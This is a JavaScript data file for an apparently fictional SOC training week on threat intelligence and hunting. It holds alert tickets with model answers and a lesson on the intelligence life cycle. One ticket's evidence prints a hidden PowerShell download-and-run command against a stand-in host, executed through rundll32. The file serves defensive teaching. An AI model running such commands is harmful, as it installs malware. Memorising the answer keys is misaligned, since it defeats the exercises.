window.SOC_addTechniques([
  { id: 'T1219', name: 'T1219 Remote Access Tools' },
  { id: 'T1071.001', name: 'T1071.001 Application Layer Protocol: Web Protocols' },
  { id: 'T1133', name: 'T1133 External Remote Services' },
  { id: 'T1078.002', name: 'T1078.002 Valid Accounts: Domain Accounts' },
  { id: 'T1021.001', name: 'T1021.001 Remote Services: Remote Desktop Protocol' },
  { id: 'T1003.001', name: 'T1003.001 OS Credential Dumping: LSASS Memory' },
  { id: 'T1553.005', name: 'T1553.005 Subvert Trust Controls: Mark-of-the-Web Bypass' },
  { id: 'T1218.011', name: 'T1218.011 System Binary Proxy Execution: Rundll32' },
  { id: 'T1105', name: 'T1105 Ingress Tool Transfer' },
  { id: 'T1071', name: 'T1071 Application Layer Protocol' },
  { id: 'T1566', name: 'T1566 Phishing' },
  { id: 'T1021', name: 'T1021 Remote Services' },
  { id: 'T1053', name: 'T1053 Scheduled Task/Job' },
  { id: 'T1003', name: 'T1003 OS Credential Dumping' },
  { id: 'T1204', name: 'T1204 User Execution' },
  { id: 'T1218', name: 'T1218 System Binary Proxy Execution' },
  { id: 'T1078', name: 'T1078 Valid Accounts' },
  { id: 'T1059', name: 'T1059 Command and Scripting Interpreter' },
  { id: 'T1567', name: 'T1567 Exfiltration Over Web Service' }
]);

window.SOC_addAlerts([
  { id: 'w9-queue', week: 9, title: 'Week 9 intel desk queue (Monday)', note: 'Monday 2027-03-08, day shift. Every ticket here started with threat intelligence: a feed match, a sweep, a sharing request, an advisory or a hunting lead. Use the Investigate buttons before you decide. Model answers are shown after each submission.' }
], [
{
  id: 'KST-9101', set: 'w9-queue', time: '2027-03-08 07:10 CST', source: 'SIEM threat intel match (MISP export)', toolSeverity: 'High',
  title: 'Threat intel match: 93 hosts contacted SLAG RIVER address 198.51.100.140',
  context: [['Indicator', '198.51.100.140 (ip-dst) from AA27-048A, MISP event 101. The publisher set the IDS flag.'], ['Data matched', 'Proxy daily summary, 6 February to 7 March 2027 (UTC)'], ['Asset criticality', 'Mixed: Finance, Engineering, IT, HR and Plant 1 workstations']],
  evidence: `Rule:      TI-03 "Proxy destination matches an IDS-flagged MISP attribute"
Indicator: 198.51.100.140   type ip-dst   event 101 (AA27-048A, TLP:CLEAR)
Matches:   750 proxy rows from 93 hosts, 2027-02-06 to 2027-03-07, action allowed on every row
Publisher's comment on the attribute:
  "vendor-remit.example was briefly hosted here. Shared hosting address used by hundreds of legitimate sites."`,
  pivots: [['Proxy categories', 'pumpparts-supplier.example: Business/Suppliers (Kestrel\'s approved parts catalogue). fonts.webcdn.example: Content delivery (web fonts embedded in many sites).'], ['Passive DNS', '198.51.100.140 is a shared hosting and CDN edge address. More than 400 domains resolved to it in February.']],
  links: [
    { label: 'Search: which sites on 198.51.100.140, and how many hosts', tool: 'search', q: 'index=summary sourcetype=kestrel:proxy:daily dest_ip=198.51.100.140 earliest="02/06/2027:00:00:00" latest="03/08/2027:00:00:00" | stats count dc(host) AS hosts values(action) AS action BY dest_domain', datasets: ['w09-kestrel-proxy-30d'] },
    { label: 'Search: any trace of vendor-remit.example', tool: 'search', q: 'index=summary (dest_domain=vendor-remit.example OR query=vendor-remit.example) earliest="02/06/2027:00:00:00" latest="03/08/2027:00:00:00" | stats count', datasets: ['w09-kestrel-proxy-30d', 'w09-kestrel-dns-30d'] },
    { label: 'Open AA27-048A in the Threat Intel Platform', tool: 'intel', scenario: 'w09-advisories' }
  ],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1071.001', 'T1071'], escalate: false },
  explain: 'The address really is in 750 proxy rows, but the alert claims Kestrel hosts contacted SLAG RIVER infrastructure, and they did not: they loaded web fonts and Kestrel\'s parts catalogue from a shared CDN address, and the actor\'s domain vendor-remit.example appears nowhere in the data. The condition the alert describes did not happen: false positive, P4. For the technique, "none" and T1071.001 (the web traffic to actor infrastructure that TI-03 is built to catch) are both accepted. Fix the cause, not the symptom: in MISP turn the IDS flag off on this attribute (keep it as context), record a false-positive sighting (type 1), and propose a warninglist for shared hosting and CDN addresses. You will make exactly that decision on Tuesday.'
},
{
  id: 'KST-9102', set: 'w9-queue', time: '2027-03-08 07:24 CST', source: 'SIEM retrospective IOC sweep', toolSeverity: 'Medium',
  title: 'Retrospective match: KST-LT-0316 requested SLAG RIVER payload site docs-share-review.test',
  context: [['User', 'ptorres (Plant 1, Sedalia)'], ['Host', 'KST-LT-0316 (10.30.1.26, Plant 1 laptop)'], ['Asset criticality', 'Standard']],
  evidence: `Sweep:  AA27-048A IDS-flagged domains and IPs against 30 days of proxy and DNS summaries
Proxy:  2027-02-19  first seen 20:37:12 UTC  KST-LT-0316 (10.30.1.26)  user ptorres
        dest docs-share-review.test (198.51.100.62):443  requests 1  bytes_in 1830  action blocked
DNS:    2027-02-19  KST-LT-0316  docs-share-review.test  A  198.51.100.62`,
  pivots: [['Email gateway', '2027-02-19 20:35 UTC: "Remittance advice - payment confirmation" from billing@vendor-remit.example delivered to ptorres and two other Plant 1 users. Still in all three mailboxes.'], ['Proxy policy', 'docs-share-review.test was blocked in the category "Newly registered domain".']],
  links: [
    { label: 'Search: everything KST-LT-0316 did with the SLAG RIVER site', tool: 'search', q: 'index=summary host=KST-LT-0316 (dest_domain=docs-share-review.test OR query=docs-share-review.test) earliest="02/06/2027:00:00:00" latest="03/08/2027:00:00:00" | table date_utc first_seen_utc sourcetype user dest_domain dest_ip answer requests bytes_in action', datasets: ['w09-kestrel-proxy-30d', 'w09-kestrel-dns-30d'] },
    { label: 'Search: new executables on KST-LT-0316, 19 to 20 February', tool: 'search', q: 'index=edr sourcetype=edr:file host=KST-LT-0316 earliest="02/19/2027:00:00:00" latest="02/21/2027:00:00:00" | table timestamp_utc user file_path signer', datasets: ['w09-kestrel-edr-file-events-30d'] },
    { label: 'Open the Threat Intel Platform', tool: 'intel', scenario: 'w09-advisories' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1566.002', 'T1566'], escalate: false },
  explain: 'The phishing link was real and ptorres clicked it, so true positive (T1566.002). The proxy blocked the only request, nothing was downloaded, and the only new executable EDR recorded on the laptop on 19 or 20 February is the signed EDR agent update (SYSTEM, 04:09 UTC on the 20th), so the attack stopped at delivery. Kestrel rates a phish that reached a user without compromise P3, and it does not need Tier 2. Purge the message from all three mailboxes, block the sender domain, talk to ptorres, and record a sighting (type 0) on docs-share-review.test in MISP because it was genuinely seen at Kestrel. Note the time: 20:37 UTC is 14:37 CST.'
},
{
  id: 'KST-9103', set: 'w9-queue', time: '2027-03-08 07:41 CST', source: 'Kestrel MISP publish check', toolSeverity: 'Medium',
  title: 'TLP:RED event queued for sharing with the MFG-ISAC community',
  context: [['Event', '4133, created by tquinn (SOC Tier 1)'], ['Requested distribution', 'Connected communities (MFG-ISAC and its connected instances)'], ['Asset criticality', 'Not applicable (information handling)']],
  evidence: `Check:        Publish held for review (rule: events tagged tlp:red never leave Kestrel)
Event 4133:   "Peer briefing 2027-03-05: active intrusion at a Missouri valve maker"
Tags:         tlp:red
Distribution: Connected communities     Publish requested 07:36 CST
Attributes:   ip-dst x2 (IDS on), domain x1 (IDS on), text "Victim: [valve maker's company name]"`,
  pivots: [['Source of the information', 'A phone call on Friday 5 March between the valve maker\'s CISO, Priya Natarajan and Marcus Chen. The caller said the details were TLP:RED: for the three people on the call only.'], ['SOC mailbox, 07:30 CST', 'Kestrel\'s MDR provider asks for "the TLP:RED indicators from Friday" so it can load them into its EDR for Kestrel.'], ['tquinn\'s note on the event', '"Marcus forwarded his call notes so I could get the IPs into MISP and sweep."']],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['none'], escalate: false },
  explain: 'An unauthorized disclosure was really about to happen, so true positive, and it is a policy violation with no compromise: P3. TLP:RED means the named recipients only. It cannot go to the ISAC community, to the MDR provider, or even into Kestrel\'s own shared MISP, and forwarding the call notes already went further than the source allowed. Cancel the publish, delete the event (or at minimum set Your organisation only and remove the victim name), decline the MDR request, and tell Marcus. The right path is for Marcus to ask the valve maker\'s CISO to release the indicators at TLP:AMBER+STRICT, or TLP:AMBER if the MDR provider needs them, so the SOC can sweep. You can stop the publish yourself, so this is not an escalation.'
},
{
  id: 'KST-9104', set: 'w9-queue', time: '2027-03-08 08:02 CST', source: 'Kestrel MISP feed: course advisories', toolSeverity: 'High',
  title: 'New advisory: AA27-063A, COPPER FOUNDRY targets U.S. pump and valve manufacturers',
  context: [['Publisher', 'Joint Advisory Program (fictional), released 2027-03-04, TLP:CLEAR'], ['Indicators', '10, observed 2026-10-15 to 2027-02-10'], ['Asset criticality', 'High: engineering data, the file server and the VPN appliance']],
  evidence: `Event 102   AA27-063A: COPPER FOUNDRY targets engineering data at U.S. industrial manufacturers
Fetched     2027-03-08 06:00 CST into Kestrel MISP
Summary     Espionage actor; pump, valve and flow-control makers; enters through VPN appliances,
            then engineering workstations and file servers. "Network defenders should prioritize
            hunting for the behaviors described below over blocking the listed indicators."`,
  pivots: [['Asset inventory', 'KST-VPN-01 is the appliance family named in the advisory. Its firmware was patched for the listed vulnerabilities on 2026-11-02.'], ['Engineering workstations', 'Engineering users are local administrators on their own workstations (risk exception RISK-014). Sysmon runs on Engineering and servers.'], ['SOP-INT-02', 'An advisory that matches Kestrel\'s sector and technology goes to Tier 2 the same day as a hunt request, with an IOC sweep and a structured intel summary attached.']],
  links: [
    { label: 'Open event 102 in the Threat Intel Platform', tool: 'intel', scenario: 'w09-advisories' },
    { label: 'Open the advisory layers in the ATT&CK Navigator', tool: 'attack', scenario: 'w09-advisories' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1133', 'T1078.002', 'T1190', 'T1021.001', 'T1053.005', 'T1003.001', 'T1071.001', 'T1567.002', 'T1078', 'T1021', 'T1053', 'T1003', 'T1071', 'T1567'], escalate: true },
  explain: 'The advisory is credible, describes an actor going after exactly Kestrel\'s sector, and names the VPN appliance Kestrel runs: relevant intelligence that needs action, so treat it as a true positive for Kestrel. There is no evidence of compromise yet, so P3, but SOP-INT-02 sends it to Tier 2 today as a hunt request: escalate. Because the appliance is patched, the more likely way in is valid credentials over the VPN (T1133, T1078.002), so that is where the hunt should start. The indicators stop on 10 February, so a clean sweep alone will not settle the question. You run this hunt on Thursday.'
},
{
  id: 'KST-9105', set: 'w9-queue', time: '2027-03-08 08:30 CST', source: 'EDR file hash matched to MISP', toolSeverity: 'High',
  title: 'Hash match: SLAG RIVER tool found on four Plant 1 laptops',
  context: [['Hosts', 'KST-LT-0303, KST-LT-0307, KST-LT-0311, KST-LT-0319 (Plant 1, Sedalia)'], ['Indicator', 'SHA-256 b8228a00...dd38c3 from AA27-048A, IDS flag set by the publisher'], ['Asset criticality', 'Standard']],
  evidence: `Rule:      TI-05 "New file hash matches an IDS-flagged MISP attribute"
Indicator: b8228a00d615efb6ab5ef04fb4bcaea3d4f96cc2d03ed5e905342e9417dd38c3
Publisher: "RemoteDesk Pro 8.4.1 installer. Legitimate, vendor-signed file installed by affiliates."
Matches:   4 EDR new-executable events, C:\\Users\\<user>\\Downloads\\RemoteDesk_Setup.exe
           signer RemoteDesk Software GmbH`,
  pivots: [['Software inventory', 'RemoteDesk Pro 8.4.1 is approved for Plant 1 equipment vendors under exception EXC-031.'], ['Plant 1 visitor log', 'Pump-line vendor technicians were on site in Sedalia on 9, 14, 19 and 24 February.'], ['EDR', 'No PsExec, rclone, vssadmin or new services on any of the four laptops in 30 days.']],
  links: [
    { label: 'Search: the four installs', tool: 'search', q: 'index=edr sourcetype=edr:file sha256=b8228a00d615efb6ab5ef04fb4bcaea3d4f96cc2d03ed5e905342e9417dd38c3 earliest="02/06/2027:00:00:00" latest="03/08/2027:00:00:00" | table timestamp_utc host user file_path signer', datasets: ['w09-kestrel-edr-file-events-30d'] }
  ],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1219'], escalate: false },
  explain: 'The match is real: the file is the installer SLAG RIVER affiliates abuse. But it was installed on the four days approved vendors were on site, under EXC-031, and none of the affiliate behavior that would follow (PsExec, rclone, shadow copy deletion) appears. Real activity, authorized: benign true positive, P4, cite EXC-031. Compare KST-9101, where the alert\'s claim itself was false. The lasting fix is the same in both: legitimate software and shared infrastructure are context in MISP, never IDS-flagged indicators.'
},
{
  id: 'KST-9106', set: 'w9-queue', time: '2027-03-08 09:05 CST', source: 'Hunting lead: rare user agent (weekly stack)', toolSeverity: 'Low',
  title: 'Rare user agent: python-requests from one Engineering workstation',
  context: [['Host', 'KST-ENG-WS-022 (10.10.30.32)'], ['User', 'bwalsh (Engineering)'], ['Asset criticality', 'High (engineering data)']],
  evidence: `Analytic:  HL-UA-01 "User agent seen on 1 host in 30 days"
UA:        python-requests/2.32.3
Host:      KST-ENG-WS-022   user bwalsh
Dest:      api.cad-library.vendor.example (203.0.113.62):443
Activity:  13 days between 2027-02-08 and 2027-03-05, 1,807 requests, weekdays only`,
  pivots: [['IT notes', 'Parts-library sync script in Python against the CAD library vendor API. Approved exception EXC-027, owner bwalsh.'], ['Destination', 'api.cad-library.vendor.example is the API of Kestrel\'s licensed CAD parts library. Engineering browsers use cad-library.vendor.example every day.']],
  links: [
    { label: 'Search: stack proxy user agents by host count', tool: 'search', q: 'index=summary sourcetype=kestrel:proxy:daily earliest="02/06/2027:00:00:00" latest="03/08/2027:00:00:00" | stats dc(host) AS hosts sum(requests) AS requests values(dest_domain) AS destinations BY user_agent | sort hosts | head 5', datasets: ['w09-kestrel-proxy-30d'] },
    { label: 'Search: python-requests activity by day', tool: 'search', q: 'index=summary sourcetype=kestrel:proxy:daily user_agent="python-requests*" earliest="02/06/2027:00:00:00" latest="03/08/2027:00:00:00" | table date_utc host user dest_domain requests first_seen_utc last_seen_utc', datasets: ['w09-kestrel-proxy-30d'] }
  ],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1071.001', 'T1071'], escalate: false },
  explain: 'A rare user agent is a lead, not a verdict. This one is a documented script run by one engineer, on weekdays, to the vendor API that matches its purpose, under EXC-027. The analytic\'s condition really happened (one host, one rare user agent), and it is authorized: benign true positive, P4. For the technique, "none" is right because nothing malicious happened, and T1071.001 (the web-protocol C2 behavior this analytic hunts for) is also accepted. Record the verdict and the evidence in the hunt log and add the host, user agent and destination to the hunt baseline so the same lead does not return every week. The same stack has two other single-host user agents; you will run that hunt properly on Wednesday.'
},
{
  id: 'KST-9107', set: 'w9-queue', time: '2027-03-08 09:20 CST', source: 'Hunting lead: scheduled task stack (Engineering and servers)', toolSeverity: 'Medium',
  title: 'Scheduled task found on only one server: \\Kestrel\\SQLMaint on KST-SQL-01',
  context: [['Host', 'KST-SQL-01 (10.20.2.30, ERP database server)'], ['Account', 'KESTREL\\svc_sql (SQL service account)'], ['Asset criticality', 'Critical']],
  evidence: `Analytic:   HL-TASK-02 "Scheduled task present on fewer than 2 hosts"
Task:       \\Kestrel\\SQLMaint   host KST-SQL-01   run as KESTREL\\svc_sql   author KESTREL\\adm_jsmith
Command:    "C:\\Program Files\\Microsoft SQL Server\\Client SDK\\ODBC\\170\\Tools\\Binn\\SQLCMD.EXE" -i D:\\Maint\\index-rebuild.sql
Registered: 2025-11-20 16:05:33`,
  pivots: [['Change record', 'CHG-2140 (November 2025): weekly index rebuild on KST-SQL-01, run as svc_sql, task created by adm_jsmith.'], ['Signer', 'SQLCMD.EXE is signed by Microsoft Corporation and sits in the SQL Server client tools folder.'], ['EDR', 'The task runs every Sunday at 02:00 CST and finishes in about 40 minutes.']],
  links: [
    { label: 'Search: the task in the inventory', tool: 'search', q: '| inputlookup d4_schtasks_eng_servers_2027_03_10 | search task="*SQLMaint" | table host task command run_as author registered', datasets: ['w09-d4-schtasks-eng-servers-2027-03-10'] },
    { label: 'Open KST-SQL-01 in Kestrel EDR', tool: 'edr', scenario: 'w09-advisory', view: 'host', host: 'KST-SQL-01', tab: 'persistence' }
  ],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1053.005', 'T1053'], escalate: false },
  explain: 'Rare, but fully explained: a signed Microsoft tool, the right service account, a task created 16 months ago by the IT admin under CHG-2140, and a weekly run that matches the change. Benign true positive, P4, cite CHG-2140. One more thing to note in the hunt log: a cut-off of "fewer than 2 hosts" is very tight. An actor who plants the same task on two machines slips under it. Kestrel\'s hunt standard reviews everything on fewer than 5 hosts, which you will do on Thursday.'
},
{
  id: 'KST-9108', set: 'w9-queue', time: '2027-03-08 10:02 CST', source: 'SIEM threat intel match (new OSINT IP feed)', toolSeverity: 'High',
  title: 'Threat intel match: 97 hosts contacted 192.0.2.43, listed as C2',
  context: [['Feed', '"OSINT C2 IP list", enabled 2027-03-07, no track record'], ['Indicator', '192.0.2.43, feed comment "C2 contacted by sample in public sandbox run"'], ['Asset criticality', 'Critical (every proxied server is in the match)']],
  evidence: `Rule:      TI-03 "Proxy destination matches an IDS-flagged MISP attribute"
Indicator: 192.0.2.43   type ip-dst   feed "OSINT C2 IP list"
Matches:   568 proxy rows from 97 hosts, 2027-02-06 to 2027-03-07
           every proxied server, every day; workstations on some days`,
  pivots: [['Asset inventory', 'cloud.edr-vendor.example is the cloud console of Kestrel\'s EDR vendor. Every EDR agent checks in there.'], ['Sandbox report', 'The public sandbox behind the feed entry runs its analysis machines with the same commercial EDR agent installed.']],
  links: [
    { label: 'Search: destination and user agent for 192.0.2.43', tool: 'search', q: 'index=summary sourcetype=kestrel:proxy:daily dest_ip=192.0.2.43 earliest="02/06/2027:00:00:00" latest="03/08/2027:00:00:00" | stats count dc(host) AS hosts BY dest_domain user_agent', datasets: ['w09-kestrel-proxy-30d'] }
  ],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1071.001', 'T1071'], escalate: false },
  explain: 'Every match is the EDR agent (user agent EDRAgent/7.2) checking in with its own vendor\'s cloud. The feed entry is wrong: the sandbox recorded its own security agent\'s traffic next to the sample. The condition the alert describes, contact with a C2 server, did not happen: false positive, P4. Record a false-positive sighting (type 1) against the feed attribute, add the EDR vendor\'s cloud addresses to a Kestrel warninglist, and rate the new feed (no track record, so F) before it is allowed to flag values for detection.'
},
{
  id: 'KST-9109', set: 'w9-queue', time: '2027-03-08 10:40 CST', source: 'EDR hunt query HQ-048A-2 (from AA27-048A detection guidance)', toolSeverity: 'Medium',
  title: 'Disk image mounted and shortcut launched hidden PowerShell on a Purchasing workstation',
  context: [['User', 'tgarcia (Purchasing; enters supplier invoices)'], ['Host', 'KST-PUR-WS-003 (Windows 11)'], ['Asset criticality', 'High (payment workflow)']],
  evidence: `10:31:52 CST  explorer.exe mounted C:\\Users\\tgarcia\\Downloads\\Remittance_0308.iso as E:\\
10:32:05 CST  E:\\Remittance_0308.pdf.lnk started:
              powershell.exe -w hidden -nop -c "iwr hxxps://remit-docs[.]test/v/ld.dat -OutFile $env:TEMP\\ld.dat; rundll32 $env:TEMP\\ld.dat,Start"
10:32:07 CST  powershell.exe -> 192.0.2.118:443 (remit-docs.test, first seen at Kestrel)
10:32:09 CST  rundll32.exe C:\\Users\\tgarcia\\AppData\\Local\\Temp\\ld.dat,Start -> 192.0.2.118:443 every 60 seconds`,
  pivots: [['Email gateway', '10:27 CST: "Remittance advice - payment confirmation" from accounts@vendor-remitt.example, a new look-alike that is not in AA27-048A or the ISAC addendum.'], ['MISP', 'No event holds remit-docs.test, vendor-remitt.example or 192.0.2.118.'], ['EDR, 10:40 CST', 'rundll32.exe is still connecting every 60 seconds. No logons from KST-PUR-WS-003 to other hosts yet.']],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1204.002', 'T1553.005', 'T1059.001', 'T1566.002', 'T1218.011', 'T1105', 'T1204', 'T1059', 'T1566', 'T1218'], escalate: true },
  explain: 'Every step matches the AA27-048A playbook: a remittance lure, a disk image whose contents skip Mark-of-the-Web (T1553.005), a shortcut that runs hidden PowerShell (T1204.002, T1059.001), and a loader run through rundll32 that now beacons. None of the advisory\'s indicators match, because the affiliate brought new infrastructure; the behavior-based hunt query caught it anyway. Confirmed malware with live C2 on a payment workstation: true positive, P2, escalate now and recommend isolating KST-PUR-WS-003 in the EDR. Afterwards, add the new domain, IP and sender to a Kestrel MISP event with the IDS flag on.'
},
{
  id: 'KST-9110', set: 'w9-queue', time: '2027-03-08 11:15 CST', source: 'Hunting analytic HL-LSASS-01 (Sysmon event 10 baseline)', toolSeverity: 'High',
  title: 'LSASS opened by a reader not in the baseline on 42 hosts',
  context: [['Hosts', '42: all 30 Engineering workstations and the 12 servers with Sysmon'], ['Analytic', 'Alerts on any SourceImage and GrantedAccess pair not in the approved-reader list (exact full path)'], ['Asset criticality', 'Critical (domain controllers included)']],
  evidence: `First seen    2027-03-08 03:10 UTC, on 42 of 42 hosts within 40 minutes
SourceImage   C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26020.3-0\\MsMpEng.exe
SourceUser    NT AUTHORITY\\SYSTEM     GrantedAccess 0x1400
Signer        Microsoft Corporation (valid)
Baseline row  C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26010.5-0\\MsMpEng.exe   0x1400`,
  pivots: [['WSUS', 'Defender platform update 4.18.26020.3 approved for all hosts and installed overnight 7 to 8 March.'], ['Sysmon, same hosts', 'No events from the old 4.18.26010.5-0 path after 03:10 UTC. Same mask as before.']],
  links: [
    { label: 'Search: the approved readers in the last 30 days', tool: 'search', q: 'index=wineventlog source="w09-d4-sysmon10-lsass-30d.csv" earliest="02/06/2027:00:00:00" latest="03/08/2027:00:00:00" | stats count dc(Computer) AS hosts BY SourceImage GrantedAccess | sort - hosts', datasets: ['w09-d4-sysmon10-lsass-30d'] }
  ],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1003.001', 'T1003'], escalate: false },
  explain: 'Apply the two questions. Did the condition the analytic describes happen? Yes: a SourceImage path that is not on the approved list (exact full path) opened LSASS on 42 hosts, because Microsoft Defender updated its platform overnight and the path now contains a new version folder. Was it authorized? Yes: the update was approved in WSUS, the file is Microsoft-signed, the old path went quiet at the same moment, and the mask is still 0x1400, query rights only with no PROCESS_VM_READ. Real activity, authorized: benign true positive, P4. For the technique, "none" and T1003.001 (the LSASS credential dumping this analytic hunts for) are both accepted. Tune the baseline to the signer plus a version wildcard (...\\Windows Defender\\Platform\\*\\MsMpEng.exe signed by Microsoft) instead of one version folder, and note in the hunt log that baselines go stale every time software updates.'
}
]);

window.SOC_WEEKS.push({
  n: 9,
  status: 'ready',
  title: 'Threat intelligence and threat hunting',
  goal: 'Turn a threat advisory into hunt hypotheses, run the hunts, and report findings.',
  objectives: ['1.4'],
  tools: ['SOC Console', 'Kestrel Threat Intel Platform', 'ATT&CK Navigator', 'Kestrel Search', 'Kestrel EDR'],
  deliverable: 'Hunt package',
  days: [
    {
      n: 1,
      title: 'How threat intelligence works',
      learn: { html: `
<p>Until now your work has started with an alert: a tool saw something and you decided what it meant. This week the starting point changes. Threat intelligence tells you what attackers are doing to organizations like Kestrel, and threat hunting goes looking for that behavior before any alert fires. Monday is about intelligence itself: where it comes from, how to judge it, how to share it safely, and how to turn a long advisory into something the SOC can act on.</p>

<h4>Data, information, intelligence</h4>
<p>The three words are not interchangeable, and the difference matters on the exam and on the job.</p>
<ul>
<li><strong>Data</strong> is a raw fact with no context: <code>198.51.100.83</code>, a SHA-256 hash, a domain name.</li>
<li><strong>Information</strong> is data with context: "198.51.100.83 scanned VPN portals at three manufacturers on 2 March."</li>
<li><strong>Intelligence</strong> is information that has been analyzed against a question someone needs answered, so a decision can be made: "COPPER FOUNDRY is scanning VPN portals of pump and valve makers in the Midwest. Kestrel fits the target profile and runs the same VPN appliance. Patch this week and hunt for the actor's persistence method."</li>
</ul>
<p>A feed of 40,000 IP addresses is data. It becomes intelligence only when someone answers "so what, for us?" Most of an intelligence analyst's value is in that last step.</p>

<h4>The intelligence life cycle</h4>
<p>Intelligence work runs in a loop with six phases. Every mature program, from a national agency to a two-person team inside a SOC, follows some version of it.</p>
<table>
<tr><th>Phase</th><th>What happens</th><th>Kestrel example</th></tr>
<tr><td>1. Direction (planning and requirements)</td><td>Stakeholders say what they need to know. These needs are written as <strong>intelligence requirements</strong>. The most important are <strong>priority intelligence requirements (PIRs)</strong>.</td><td>CISO Priya Natarajan sets a PIR: "Which threat actors are targeting U.S. industrial manufacturers, and how do they get in?"</td></tr>
<tr><td>2. Collection</td><td>Gather raw material from sources chosen to answer the requirements.</td><td>Subscribe to CISA advisories, join the manufacturing ISAC, pull two open-source feeds, export Kestrel's own incident data.</td></tr>
<tr><td>3. Processing</td><td>Turn raw material into a usable form: translate, parse, de-duplicate, normalize fields, load into a platform.</td><td>Parse advisory PDFs into a table of indicators and ATT&amp;CK techniques; remove duplicates between feeds; load into MISP.</td></tr>
<tr><td>4. Analysis</td><td>Judge relevance, reliability and meaning. Connect pieces. Produce an assessment with a stated confidence.</td><td>"Kestrel runs the targeted VPN appliance, and two ISAC members in our sector were hit last month. Likelihood of targeting: high."</td></tr>
<tr><td>5. Dissemination</td><td>Deliver the product to the people who need it, in the form they can use, with sharing rules.</td><td>A one-page brief to the CISO, a hunt request to Tier 3, indicators pushed to the SIEM, TLP marking on everything.</td></tr>
<tr><td>6. Feedback</td><td>Consumers say whether the product helped. Requirements are adjusted. The loop starts again.</td><td>Tier 3 reports the indicators were stale but the TTP section led to a finding. Next cycle: collect more behavior detail, fewer IP lists.</td></tr>
</table>
<p>Two points matter in practice. First, direction comes first. Without requirements, collection turns into hoarding feeds, and analysts drown in data nobody asked for. Second, feedback is the phase most teams skip, and it is the one that makes the program improve. If nobody tells the intel team that last month's IP list produced 900 false positives, next month's list will be the same.</p>
<div class="callout"><strong>Exam tip:</strong> questions often describe an activity and ask for the phase. Writing what leadership needs to know is direction. Normalizing and de-duplicating is processing. Rating reliability and drawing conclusions is analysis. Sending a report or pushing indicators to tools is dissemination. Consumers saying "this was useful" or "this was noise" is feedback.</div>

<h4>Four levels of intelligence</h4>
<p>Intelligence is produced for different audiences at different levels of detail. CySA+ expects you to match a product to its level.</p>
<table>
<tr><th>Level</th><th>Audience</th><th>Time horizon</th><th>Typical content</th><th>Example</th></tr>
<tr><td>Strategic</td><td>Executives, board</td><td>Months to years</td><td>Trends, risk to the business, who is targeting the sector and why</td><td>"State-backed espionage against U.S. pump manufacturers rose this year; our product designs are the likely target."</td></tr>
<tr><td>Operational</td><td>SOC and IR leads, security managers</td><td>Weeks</td><td>Specific campaigns, actor intent and capability, timing</td><td>"A campaign against VPN appliances in our sector started in January and is still active."</td></tr>
<tr><td>Tactical</td><td>Detection engineers, hunters, Tier 2 and 3</td><td>Days to weeks</td><td>Tactics, techniques and procedures (TTPs) mapped to ATT&amp;CK</td><td>"The actor creates scheduled tasks under fake Windows folders and dumps LSASS with rundll32 and comsvcs.dll."</td></tr>
<tr><td>Technical</td><td>Tools and Tier 1</td><td>Hours to days</td><td>Indicators of compromise: IPs, domains, hashes, URLs</td><td>"Block 198.51.100.83 and alert on the hash 07994fb5..."</td></tr>
</table>
<p>Some vendors merge tactical and technical into one level and call the whole thing "tactical." When a question lists all four, use the split above: TTPs are tactical, raw indicators are technical. Technical intelligence is the easiest to automate and the quickest to go stale, because attackers change IPs and recompile malware cheaply. Tactical intelligence lasts much longer because changing how you operate is expensive. You will see this idea again on Tuesday as the Pyramid of Pain.</p>

<h4>Where intelligence comes from</h4>
<table>
<tr><th>Source type</th><th>Examples</th><th>Strengths</th><th>Weaknesses</th></tr>
<tr><td>Open source (OSINT)</td><td>Vendor and researcher blogs, public feeds, malware sandboxes, social media, code repositories, public paste sites</td><td>Free, broad, fast</td><td>Uneven quality, lots of duplication, little context about your sector</td></tr>
<tr><td>Commercial</td><td>Paid threat intelligence platforms and feeds, vendor reporting on named actors, brand and dark web monitoring services</td><td>Curated, analyst-written, often sector-specific</td><td>Cost; quality varies by vendor; marked with license restrictions</td></tr>
<tr><td>ISACs and ISAOs</td><td>Information Sharing and Analysis Centers by sector. <strong>MS-ISAC</strong> serves U.S. state, local, tribal and territorial governments. The <strong>Manufacturing ISAC (MFG-ISAC)</strong> serves manufacturers like Kestrel. Others cover finance, health, energy and more.</td><td>Peers in your sector share what is hitting them now, often before public reporting</td><td>Only as good as member participation; much of it is restricted by TLP</td></tr>
<tr><td>Government</td><td><strong>CISA</strong> cybersecurity advisories and alerts, the Known Exploited Vulnerabilities (KEV) catalog, CISA's Automated Indicator Sharing (AIS) service, FBI FLASH reports and Private Industry Notifications (PINs)</td><td>Authoritative, free, often based on incident response at many victims</td><td>Published after investigation, so indicators may already be old</td></tr>
<tr><td>Closed sources</td><td>Invitation-only trust groups, analyst-to-analyst sharing, criminal forums and marketplaces monitored by specialists</td><td>Early warning (for example, someone selling access to your network)</td><td>Hard to verify; legal and safety concerns; claims are often exaggerated</td></tr>
<tr><td>Internal</td><td>Your own incidents, alerts, hunts, phishing reports and vulnerability data</td><td>Most relevant source you have; already about your environment</td><td>Only covers what you have seen</td></tr>
</table>
<p>A healthy program blends these. Kestrel's intelligence requirements are mostly about its sector, so the ISAC and government advisories carry the most weight, with commercial and open sources filling gaps. Never forget internal intelligence: the phishing campaign that hit Kestrel's finance team last month tells you more about next month than any global feed.</p>
<div class="callout"><strong>Analyst tip:</strong> do not paste internal Kestrel details, such as host names or the CEO's email address, into public sandboxes or search sites while researching. Many public services share submissions with other users, and you may alert the attacker that you are investigating.</div>

<h4>Judging intelligence: reliability and credibility</h4>
<p>Before you act on a piece of intelligence, ask two separate questions. How reliable is the source? And how believable is this particular piece of information? A trusted source can pass on a rumor, and a source you have never heard of can be right. The <strong>Admiralty code</strong> (also called the NATO system) rates the two separately and writes them together, such as <strong>B2</strong>.</p>
<table>
<tr><th>Source reliability</th><th>Meaning</th><th>Information credibility</th><th>Meaning</th></tr>
